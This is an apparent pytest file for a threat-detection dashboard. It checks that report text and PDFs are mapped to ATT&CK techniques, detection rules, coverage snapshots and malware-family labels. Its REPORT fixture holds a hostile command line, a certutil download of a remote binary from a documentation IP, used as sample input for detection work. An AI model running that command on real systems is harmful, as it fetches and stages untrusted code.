"""Tests for the FYP-II dashboard routes (dashboard/fyp2_api.py)."""
import base64
import os
import sys

import pytest

REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, REPO)
sys.path.insert(0, os.path.join(REPO, "tests"))

from dashboard.app import app  # noqa: E402
from dashboard.library_api import reset_library  # noqa: E402
from dashboard.fyp2_api import reset_history  # noqa: E402
from test_pdf_reports import make_pdf  # noqa: E402

REPORT = "The actor ran whoami /priv and then certutil.exe -urlcache -split -f http://198.51.100.4/a.bin a.exe"


@pytest.fixture
def client(tmp_path):
    reset_library(str(tmp_path / "lib.db"))
    reset_history(str(tmp_path / "hist.db"))
    yield app.test_client()
    reset_library(None)
    reset_history(None)


def test_pipeline_text_then_library_and_coverage(client):
    r = client.post("/api/fyp2/pipeline", json={"text": REPORT, "model": "fake:reference"}).get_json()
    assert {i["technique"] for i in r["items"]} == {"T1033", "T1105"}
    assert all(i["status"] == "ready" for i in r["items"]) and r["rq2"]["ready"] == 2
    assert len(client.get("/api/library").get_json()["rules"]) == 2
    now = client.get("/api/coverage/now").get_json()
    assert now["counts"]["covered"] == 2 and now["techniques"]["T1033"] in ("validated", "robust")


def test_pipeline_pdf(client):
    pdf = base64.b64encode(make_pdf(REPORT)).decode()
    r = client.post("/api/fyp2/pipeline", json={"pdf_base64": pdf}).get_json()
    assert len(r["items"]) == 2
    bad = client.post("/api/fyp2/pipeline", json={"pdf_base64": "bm90IGEgcGRm"})
    assert bad.status_code == 400


def test_pipeline_refuses_bad_input(client):
    assert client.post("/api/fyp2/pipeline", json={"text": REPORT, "model": "fake:copy"}).status_code == 400
    assert client.post("/api/fyp2/pipeline", json={"text": "  "}).status_code == 400
    assert client.post("/api/fyp2/pipeline", json={"text": REPORT, "prompt": "v9"}).status_code == 400
    r = client.post("/api/fyp2/pipeline", json={"text": REPORT, "model": "no-such-model:1b"})
    assert r.status_code == 503


def test_snapshot_history_and_regression(client):
    client.post("/api/fyp2/pipeline", json={"text": REPORT})
    first = client.post("/api/coverage/snapshot", json={"note": "one"}).get_json()
    assert first["counts"]["covered"] == 2
    rid = client.get("/api/library").get_json()["rules"][0]["id"]
    client.post(f"/api/library/rule/{rid}/status", json={"status": "retired", "note": "test"})
    second = client.post("/api/coverage/snapshot", json={"note": "two"}).get_json()
    assert len(second["regressions"]) == 1
    assert [s["note"] for s in client.get("/api/coverage/history").get_json()["snapshots"]] == ["one", "two"]


def test_sandbox_route(client):
    import json
    with open(os.path.join(REPO, "data", "sandbox_samples", "sample_cape.json"), encoding="utf-8-sig") as f:
        rep = json.load(f)
    r = client.post("/api/fyp2/sandbox", json={"report": rep, "write_rules": True}).get_json()
    techs = {t["technique"] for t in r["techniques"]}
    assert {"T1105", "T1622", "T1547.001"} <= techs
    assert r["pipeline"]["items"] and "198.51.100.23" in r["yara"]
    assert client.post("/api/fyp2/sandbox", json={"report": {"x": 1}}).status_code == 400


def test_sandbox_route_cape_family(client, tmp_path, monkeypatch):
    from test_cape_family_model import _data
    from ml import cape_family_model as cfm
    raws, rows = _data()
    cfm.train_and_save(tmp_path / "m", rows=rows, log=lambda s: None)
    monkeypatch.setenv("ATIDEP_CAPE_FAMILY_DIR", str(tmp_path / "m"))
    r = client.post("/api/fyp2/sandbox", json={"report": raws[2]}).get_json()
    assert r["cape_family"]["family"] == "gamma"
    monkeypatch.setenv("ATIDEP_CAPE_FAMILY_DIR", str(tmp_path / "missing"))
    assert client.post("/api/fyp2/sandbox", json={"report": raws[2]}).get_json()["cape_family"] is None
